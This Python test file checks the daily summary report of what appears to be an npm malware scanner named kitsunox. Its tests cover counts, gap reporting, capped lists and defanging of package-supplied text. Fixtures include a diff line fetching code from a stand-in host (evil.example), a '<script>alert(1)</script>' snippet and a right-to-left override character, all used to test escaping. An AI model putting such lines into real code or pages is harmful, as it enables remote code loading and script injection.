"""The daily summary: what it counts, what it lists, and that package text in it is inert."""

from __future__ import annotations

from datetime import UTC, date, datetime, timedelta
from pathlib import Path

from conftest import linkable, make_report, prose, report_entry
from kitsunox.core.models import Evidence, EvidenceKind, Finding, Severity
from kitsunox.core.retention import HeldBlob, Hold, hold_path
from kitsunox.core.run import DataDir
from kitsunox.evaluation.ledger import LIVE_DIR
from kitsunox.evaluation.live import LiveReport, LogLine, Missed, live_paths
from kitsunox.notify import MAX_TICK_LINES, TICKS_FILE, TickRecord, append_tick
from kitsunox.reporting.daily import (
    MAX_ITEMS,
    MAX_MISSES,
    _entry_lines,
    complete_days,
    day_inputs,
    evidence_line,
    newest_live,
    render_day,
    runs_of_day,
)
from kitsunox.reporting.report import Report, ReportEntry, ScoreTerm

DAY = date(2026, 12, 16)
T0 = datetime(2026, 12, 16, 0, 5, tzinfo=UTC)


def run_id(hour: int, day: date = DAY) -> str:
    return f"{day:%Y%m%d}T{hour:02d}0500Z-npm"


def write_report(root: Path, report: Report) -> None:
    path = root / "runs" / report.run_id / "report" / "report.json"
    path.parent.mkdir(parents=True, exist_ok=True)
    path.write_text(report.model_dump_json())


def tick(hour: int, **fields: object) -> TickRecord:
    values: dict[str, object] = {
        "started": T0 + timedelta(hours=hour),
        "minutes": 20.0,
        "run_id": run_id(hour),
        "versions": 5000,
        "chained": True,
        "reports": (run_id(hour),),
        "disk_free_gb": 900.0 - hour,
        "disk_lowest_gb": 899.0 - hour,
    }
    values.update(fields)
    return TickRecord.model_validate(values)


def finding(rule: str, title: str, *evidence: Evidence, weight: float = 5.0) -> Finding:
    return Finding(
        rule_id=rule,
        rule_version=1,
        severity=Severity.HIGH,
        weight=weight,
        title=title,
        explanation="explained",
        evidence=evidence,
    )


def with_findings(entry: ReportEntry, *findings: Finding) -> ReportEntry:
    terms = tuple(
        ScoreTerm(rule_id=f.rule_id, severity=f.severity, weight=f.weight, count=1)
        for f in sorted(findings, key=lambda f: -f.weight)
    )
    return entry.model_copy(
        update={
            "findings": findings,
            "stages": tuple("Stage 2: static" for _ in findings),
            "score_terms": terms,
        }
    )


def test_a_day_counts_ticks_runs_releases_reports_and_disk(tmp_path: Path) -> None:
    for record in (
        tick(0),
        tick(1, failed=("queue",)),
        tick(2, run_id=None, versions=0, reports=(), chained=None),  # offline
        TickRecord(started=T0 + timedelta(hours=3), minutes=1, crashed="ValueError at x.py:1 f"),
        tick(4, chained=False, transient_skipped=3),
        tick(5, started=T0 - timedelta(hours=1)),  # the day before: not counted
    ):
        append_tick(tmp_path / "state", record)
    write_report(tmp_path, make_report(run_id(0), report_entry(1, "a", "1.0.0", 9, Severity.HIGH)))
    write_report(
        tmp_path,
        make_report(
            run_id(1),
            report_entry(1, "a", "1.0.0", 11, Severity.HIGH),  # again, higher: counted once
            report_entry(2, "b", "2.0.0", 6, Severity.MEDIUM),
        ),
    )
    (tmp_path / "runs" / run_id(4)).mkdir()  # no report (its stages didn't finish)
    (tmp_path / "runs" / "notes").mkdir()  # not a run
    text = render_day(tmp_path, DAY)
    assert text.startswith("# Kitsunox daily summary: 2026-12-16 (UTC)\n")
    assert (
        "- Ticks: 5 (1 crashed, 1 with failed steps, 1 offline or an outage, nothing written)"
        in text
    )
    assert "  - crashed: ValueError at x.py:1 f x1" in text
    assert "  - failed steps: queue x1" in text
    assert "- Runs: 3, 2 with a report; **1 not chained**" in text
    assert "- Releases seen: 15,000 (3 packages skipped on the network" in text
    assert "- Reported: 2 releases (M1) in 2 review items (M2), 2 packages" in text
    assert "- Disk free: 896.0 GB at the last tick (lowest 895.0 GB)" in text
    assert text.count("`a@1.0.0`") == 1
    assert f"`a@1.0.0`: score 11, high (run `{run_id(1)}`, rank 1)" in text
    assert text.index("`a@1.0.0`") < text.index("`b@2.0.0`")  # highest score first
    assert "No live evaluation has run yet" in text
    assert render_day(tmp_path, DAY) == text  # a complete day: the same bytes every time


def test_a_day_without_ticks_says_collection_was_down(tmp_path: Path) -> None:
    text = render_day(tmp_path, DAY)
    assert "- No tick ran: collection was down or not scheduled." in text
    assert "## Review items\n\nNone." in text


def test_a_day_older_than_the_tick_log_says_its_tick_data_is_gone(tmp_path: Path) -> None:
    # The tick log keeps the last MAX_TICK_LINES ticks (two weeks). `report daily` of an older
    # day said "Ticks: 0" (or "collection was down"): it was neither.
    start = T0 + timedelta(days=1)
    log = tmp_path / "state" / TICKS_FILE
    log.parent.mkdir(parents=True)
    log.write_text(
        "".join(
            TickRecord(started=start + timedelta(hours=i), minutes=20).model_dump_json() + "\n"
            for i in range(MAX_TICK_LINES)
        )
    )
    text = render_day(tmp_path, DAY)
    assert (
        "- Tick data is no longer kept for this day (the tick log keeps the last 336 ticks and "
        "now starts 2026-12-17 00:05 UTC), and no run of it is kept." in text
    )
    assert "Ticks: 0" not in text and "collection was down" not in text
    write_report(tmp_path, make_report(run_id(3), report_entry(1, "a", "1.0.0", 9, Severity.HIGH)))
    text = render_day(tmp_path, DAY)
    assert "- Ticks: not known: tick data is no longer kept for this day (the tick log" in text
    assert (
        "- Runs: 1, 1 with a report\n" in text
        and "- Reported: 1 release (M1) in 1 review item (M2), 1 package" in text
    )
    assert "Ticks: 0" not in text
    # The day the log starts in, part-way through: said so.
    text = render_day(tmp_path, start.date())
    assert "- Ticks: 24 (" in text and "the tick log starts at 00:05 UTC this day" in text
    assert "no tick for" not in text  # an hourly rhythm misses nothing
    # A log that isn't full never dropped anything: the day simply has no record.
    log.write_text(TickRecord(started=start, minutes=20).model_dump_json() + "\n")
    text = render_day(tmp_path, DAY)
    assert "- Ticks: not known: no tick is recorded for this day (the tick log starts" in text


def test_missed_ticks_are_named(tmp_path: Path) -> None:
    # Ticks that never recorded anything (a missing disk failed the unit, the machine was
    # down): the gap shows, with or without a webhook.
    for hour in (0, 1, 5):
        append_tick(tmp_path / "state", tick(hour))
    text = render_day(tmp_path, DAY)
    assert "  - **no tick for 3.7 hours** (01:25-05:05 UTC): the machine was down" in text
    so_far = render_day(tmp_path, DAY, as_of=T0 + timedelta(hours=9))
    assert "**no tick for 7.3 hours** (01:25-05:05, 05:25-09:05 UTC)" in so_far
    # While a process holds the data directory, a tick may be running that records itself
    # only when it ends (a long catch-up): the time since the last one isn't counted.
    running = render_day(tmp_path, DAY, as_of=T0 + timedelta(hours=9), running=True)
    assert "**no tick for 3.7 hours** (01:25-05:05 UTC)" in running
    assert (
        "  - a kitsunox process holds the data directory now (a tick running, or a reviewer's "
        "command): the time since the last recorded tick ended (05:25 UTC) is not counted"
    ) in running
    # A complete day has no `as_of`: nothing to leave out, nothing said.
    assert "holds the data directory" not in render_day(tmp_path, DAY, running=True)


def test_a_running_tick_before_any_recorded_one_today(tmp_path: Path) -> None:
    append_tick(tmp_path / "state", tick(-3))
    text = render_day(tmp_path, DAY, as_of=T0 + timedelta(hours=1), running=True)
    assert "- No tick has ended yet: a kitsunox process holds the data directory now." in text
    assert "no tick for" not in text


def test_today_so_far_names_its_time(tmp_path: Path) -> None:
    text = render_day(tmp_path, DAY, as_of=T0 + timedelta(hours=13, minutes=7))
    assert text.startswith("# Kitsunox today so far: 2026-12-16 (UTC), as of 13:12 UTC\n")


def test_the_list_is_capped_and_says_how_many_were_left_out(tmp_path: Path) -> None:
    entries = [
        report_entry(i, f"p{i:03d}", "1.0.0", 100 - i * 0.5, Severity.LOW)
        for i in range(1, MAX_ITEMS + 8)
    ]
    write_report(tmp_path, make_report(run_id(3), *entries))
    text = render_day(tmp_path, DAY)
    assert f"Highest score first; the first {MAX_ITEMS} of {MAX_ITEMS + 7}." in text
    assert "... and 7 more items left out of this list." in text
    assert "`p050@1.0.0`" in text and "`p051@1.0.0`" not in text
    assert len(text.encode()) < 40_000


def test_rules_and_one_evidence_line() -> None:
    snippet = "@@ -1 +1 @@\n-old()\n+fetch('https://evil.example/x')\n"
    entry = with_findings(
        report_entry(1, "x", "1.0.0", 9, Severity.HIGH),
        finding("static.network", "Network access", weight=2.0),
        finding(
            "npm.install-hook",
            "Install script added",
            Evidence(kind=EvidenceKind.FILE_SPAN, path="index.js", line_start=3, snippet=snippet),
        ),
    )
    assert evidence_line(entry) == (
        "Install script added: index.js:3: `fetch('hxxps://evil[.]example/x')`"
    )
    manifest = with_findings(
        entry,
        finding(
            "npm.install-hook",
            "Install script added",
            Evidence(
                kind=EvidenceKind.MANIFEST_FIELD,
                path="package.json:scripts.postinstall",
                after="node i.js\nmore",
            ),
        ),
    )
    assert evidence_line(manifest) == (
        "Install script added: package.json:scripts.postinstall: `node i.js`"
    )
    bare = with_findings(entry, finding("npm.new-package", "New package"))
    assert evidence_line(bare) == "New package: explained"
    assert evidence_line(report_entry(1, "x", "1.0.0", 9, Severity.HIGH)) is None


def test_more_than_five_rules_are_counted() -> None:
    findings = [finding(f"r.{i}", "t", weight=10 - i) for i in range(7)]
    entry = with_findings(report_entry(1, "x", "1.0.0", 9, Severity.HIGH), *findings)
    (_, rules, _) = _entry_lines(entry, run_id(0))
    assert rules == "  - rules: `r.0`, `r.1`, `r.2`, `r.3`, `r.4` (+2)"


HOSTILE_NAME = "evil.example\u202e"
HOSTILE_SNIPPET = (
    "x`` <script>alert(1)</script> [a](https://evil.example/p) www.evil.example "
    "me@evil.example 198.51.100.7 ![i](http://198.51.100.7/i.png) " + "A" * 400
)


def test_package_text_is_escaped_trimmed_and_defanged(tmp_path: Path) -> None:
    entry = with_findings(
        report_entry(1, HOSTILE_NAME, "1.0.0-https://x.example", 9, Severity.HIGH),
        finding(
            "static.network",
            "Title with **bold** and http://evil.example",
            Evidence(
                kind=EvidenceKind.FILE_SPAN,
                path="lib/<b>[x](https://evil.example).js",
                line_start=1,
                snippet=HOSTILE_SNIPPET,
            ),
        ),
    )
    write_report(tmp_path, make_report(run_id(0), entry))
    text = render_day(tmp_path, DAY)
    # Code spans are never linked; outside them, nothing is linkable either.
    assert not linkable(prose(text)), linkable(prose(text))
    outside = prose(text)  # inside a code span, `<script>` and `[a](...)` are shown as text
    assert "<script>" not in outside and "<b>" not in outside
    assert "](" not in outside.replace("\\](", "")  # no Markdown link survives
    assert "\u202e" not in text and "1 hidden character removed" in text
    assert "evil[.]example" in text and "198.51.100[.]7" in text and "me[@]evil[.]example" in text
    assert "A" * 200 not in text  # cut short
    line = next(x for x in text.splitlines() if x.startswith("  - evidence:"))
    assert "```" in line  # the snippet's double backtick can't close its span
    assert "\\*\\*bold\\*\\*" in line  # the title is escaped Markdown


def live_report(dataset: str, malicious: tuple[str, ...], misses: tuple[Missed, ...]) -> LiveReport:
    return LiveReport(
        dataset=dataset,
        dataset_sha256="0",
        as_of=T0,
        headline_d=7,
        windows={},
        timing={},
        unfinished_runs=0,
        unfinished_changes=0,
        pending_runs=0,
        misses=misses,
        malicious=malicious,
    )


def missed(name: str, run: str, *osv: str) -> Missed:
    return Missed(
        name=name,
        version="1.0.0",
        run_id=run,
        shape="A",
        cause="not read by Stage 2",
        osv=osv,
        verdict=None,
        tarball=True,
        score=0.0,
    )


def log_line(dataset: str, built_at: datetime) -> LogLine:
    return LogLine(
        built_at=built_at,
        dataset=dataset,
        dataset_sha256=dataset,
        label_set=dataset.removeprefix("live-"),
        versions=1000,
        malicious=40,
        reported_malicious=12,
        recall=0.3,
        precision=None,
        newly_labeled=2,
        newly_reported=1,
    )


def write_live(root: Path, *builds: tuple[LogLine, LiveReport | None]) -> None:
    live = root / LIVE_DIR
    live.mkdir(parents=True, exist_ok=True)
    with (live / "log.jsonl").open("a") as log:
        for line, report in builds:
            log.write(line.model_dump_json() + "\n")
            if report is not None:
                path = live_paths(live, line.dataset)[0]
                path.parent.mkdir(parents=True, exist_ok=True)
                path.write_text(report.model_dump_json())


def test_osv_labelled_misses_new_ones_first(tmp_path: Path) -> None:
    old = missed("old", run_id(1, DAY - timedelta(days=3)), "MAL-2026-1")
    fresh = missed("fresh", run_id(1, DAY - timedelta(days=5)), "MAL-2026-2", "GHSA-x")
    verdict_only = missed("judged", run_id(2))  # a verdict, no OSV record: not listed
    hostile = missed("me@evil.example", run_id(2), "MAL-[x](https://evil.example)")
    write_live(
        tmp_path,
        (log_line("live-a", T0 - timedelta(days=1)), live_report("live-a", ("old@1.0.0",), ())),
        (
            log_line("live-b", T0 + timedelta(hours=2)),
            live_report(
                "live-b",
                ("old@1.0.0", "fresh@1.0.0", "me@evil.example@1.0.0"),
                (old, fresh, verdict_only, hostile),
            ),
        ),
        (log_line("live-c", T0 + timedelta(days=1)), None),  # built the day after: not used
    )
    text = render_day(tmp_path, DAY)
    assert "`live-b`, built 2026-12-16 02:05 UTC: 12 of 40 flag-worthy versions reported (30%)" in (
        text
    )
    assert "3 OSV-labelled versions not reported, 2 new in this build." in text
    listed = [x for x in text.splitlines() if x.startswith("- `")]
    assert [x.split("`")[1] for x in listed] == [
        "me[@]evil[.]example@1.0.0",
        "fresh@1.0.0",
        "old@1.0.0",
    ]
    assert "**new**" in listed[1] and "**new**" not in listed[2]
    assert "`MAL-[x](hxxps://evil[.]example)`" in listed[0]
    assert "`MAL-2026-2`, `GHSA-x`; run" in listed[1]
    assert "; tarball captured but not in the label hold (it may be deleted)" in listed[1]
    assert not linkable(prose(text))
    # The day after: build c, whose report is gone.
    later = render_day(tmp_path, DAY + timedelta(days=1))
    assert "`live-c`" in later and "missing or unreadable" in later


def test_a_strict_headline_counts_malicious_versions(tmp_path: Path) -> None:
    # Decision 0031: a log line written with strict truth as the headline says "malicious".
    strict = log_line("live-s", T0 + timedelta(hours=2)).model_copy(update={"headline": "strict"})
    write_live(tmp_path, (strict, live_report("live-s", (), ())))
    text = render_day(tmp_path, DAY)
    assert "12 of 40 malicious versions reported (30%)" in text
    assert "flag-worthy" not in text


def test_a_miss_is_kept_only_while_held_and_on_disk(tmp_path: Path) -> None:
    # A ledger capture means the tarball was fetched once: retention may have deleted it before
    # the label came. "kept" needs the label hold to hold it and the blob to be on disk.
    data = DataDir(tmp_path)
    held, gone, unheld = (missed(n, run_id(1), "MAL-1") for n in ("held", "gone", "unheld"))
    write_live(
        tmp_path,
        (log_line("live-a", T0), live_report("live-a", (), (held, gone, unheld))),
    )
    on_disk = data.blobs.put(b"held tarball")
    blobs = {
        on_disk: HeldBlob(until=None, size=1, reason="labeled", ref="held@1.0.0", run_id=run_id(1)),
        "0" * 64: HeldBlob(
            until=None, size=1, reason="labeled", ref="gone@1.0.0", run_id=run_id(1)
        ),
    }
    path = hold_path(data)
    path.parent.mkdir(parents=True, exist_ok=True)
    path.write_text(Hold(updated_at=T0, cap_bytes=1, blobs=blobs).model_dump_json())

    inputs = day_inputs(tmp_path, DAY)
    assert inputs.kept == frozenset({f"{run_id(1)} held@1.0.0"})
    lines = {
        x.split("`")[1]: x for x in render_day(tmp_path, DAY).splitlines() if x.startswith("- `")
    }
    assert lines["held@1.0.0"].endswith("; tarball kept (label hold)")
    for name in ("gone@1.0.0", "unheld@1.0.0"):
        assert lines[name].endswith(
            "; tarball captured but not in the label hold (it may be deleted)"
        )

    path.write_text("not json")  # an unreadable hold keeps nothing, and doesn't crash
    assert day_inputs(tmp_path, DAY).kept == frozenset()


def test_misses_are_capped_and_new_is_unknown_without_the_earlier_report(tmp_path: Path) -> None:
    many = tuple(missed(f"m{i:02d}", run_id(i % 24), "MAL-1") for i in range(MAX_MISSES + 4))
    write_live(
        tmp_path,
        (log_line("live-a", T0 - timedelta(days=1)), None),
        (log_line("live-b", T0), live_report("live-b", (), many)),
    )
    live = newest_live(tmp_path / LIVE_DIR, DAY)
    assert live is not None and live.new is None
    text = render_day(tmp_path, DAY)
    assert "(which are new is unknown: no earlier build)" in text
    assert f"; the first {MAX_MISSES} listed." in text and "... and 4 more" in text


def test_the_first_build_counts_every_label_as_new(tmp_path: Path) -> None:
    write_live(tmp_path, (log_line("live-a", T0), live_report("live-a", ("x@1.0.0",), ())))
    live = newest_live(tmp_path / LIVE_DIR, DAY)
    assert live is not None and live.new == frozenset({"x@1.0.0"})
    assert "Every OSV-labelled version it holds was reported." in render_day(tmp_path, DAY)
    assert newest_live(tmp_path / LIVE_DIR, DAY - timedelta(days=1)) is None


def test_runs_of_a_day_and_unreadable_reports(tmp_path: Path) -> None:
    for name in (run_id(5), run_id(1), run_id(1, DAY + timedelta(days=1)), "x-npm"):
        (tmp_path / "runs" / name).mkdir(parents=True)
    assert runs_of_day(tmp_path / "runs", DAY) == (run_id(1), run_id(5))
    assert runs_of_day(tmp_path / "nothing", DAY) == ()
    path = tmp_path / "runs" / run_id(1) / "report" / "report.json"
    path.parent.mkdir()
    path.write_text("{")
    inputs = day_inputs(tmp_path, DAY)
    assert inputs.runs == (run_id(1), run_id(5)) and inputs.reports == ()


def test_complete_days() -> None:
    ticks = [tick(0, started=datetime(2026, 12, 10, 23, 0, tzinfo=UTC))]
    today = date(2026, 12, 14)
    assert complete_days(ticks, today, back=7) == [date(2026, 12, d) for d in (10, 11, 12, 13)]
    assert complete_days(ticks, today, back=2) == [date(2026, 12, 12), date(2026, 12, 13)]
    assert complete_days(ticks, date(2026, 12, 10), back=7) == []  # the first day isn't over
    assert complete_days([], today, back=7) == []


def test_a_day_counts_releases_m1_and_review_items_m2_side_by_side(tmp_path: Path) -> None:
    """Step 4 W16 (decision 0036): one package's releases of the day are one item, a
    follow-on joins its parent's item (an earlier day's: counted in M1, not in M2), and
    an audit-only draw is counted in neither."""
    append_tick(tmp_path / "state", tick(0))

    def follow_on(entry: ReportEntry, previous: str) -> ReportEntry:
        carried = Finding(
            rule_id="correlate.follow-on",
            rule_version=2,
            severity=Severity.MEDIUM,
            weight=3.0,
            title="Same flagged code as a reported earlier release",
            explanation="e",
        )
        return with_findings(entry, carried).model_copy(update={"previous_version": previous})

    write_report(
        tmp_path,
        make_report(
            run_id(0),
            report_entry(1, "kx", "1.0.1", 9, Severity.HIGH),
            report_entry(2, "kx", "1.0.2", 7, Severity.HIGH),
            follow_on(report_entry(3, "old", "2.0.1", 6, Severity.MEDIUM), "2.0.0"),
            report_entry(4, "drawn", "1.0.0", 3, Severity.MEDIUM).model_copy(
                update={"via": "audit", "entered": "audit"}
            ),
        ),
    )
    text = render_day(tmp_path, DAY)
    assert "- Reported: 3 releases (M1) in 1 review item (M2), 2 packages" in text
    assert "  - 1 of the releases belong to items of earlier days" in text
    assert "  - plus 1 only an audit draw reported (decision 0030), counted in neither" in text
    assert "  - with 1 more release: `kx@1.0.2`" in text
    assert "  - part of an item of an earlier day (a follow-on of an earlier report)" in text
    assert "Reported only by an audit draw (decision 0030; not counted in M1 or M2):" in text
    assert text.index("`kx@1.0.1`") < text.index("`old@2.0.1`") < text.index("`drawn@1.0.0`")


def test_a_shadow_mode_gate_loss_is_an_item_and_named_as_a_loss(tmp_path: Path) -> None:
    """Ultrareview of #7, finding 10: a report shadow mode made that enforce's gates would
    drop (`via` audit, no audit draw: `entered` None) counts in M1 and M2 and is listed with
    the items, then named as a shadow-mode gate loss; never as an audit draw."""
    append_tick(tmp_path / "state", tick(0))
    write_report(
        tmp_path,
        make_report(
            run_id(0),
            report_entry(1, "lost", "1.0.0", 14, Severity.HIGH).model_copy(update={"via": "audit"}),
            report_entry(2, "kept", "1.0.0", 6, Severity.MEDIUM).model_copy(
                update={"via": "funnel", "entered": "gates"}
            ),
            correlation={"funnel": {"mode": "shadow"}},
        ),
    )
    text = render_day(tmp_path, DAY)
    assert "- Reported: 2 releases (M1) in 2 review items (M2), 2 packages" in text
    assert "  - 1 of the releases only shadow mode reported: enforce mode's gates" in text
    assert "audit draw" not in text
    assert "Shadow-mode gate losses (decision 0030): reported above" in text
    items = text.index("## Review items")
    assert items < text.index("`lost@1.0.0`") < text.index("`kept@1.0.0`")
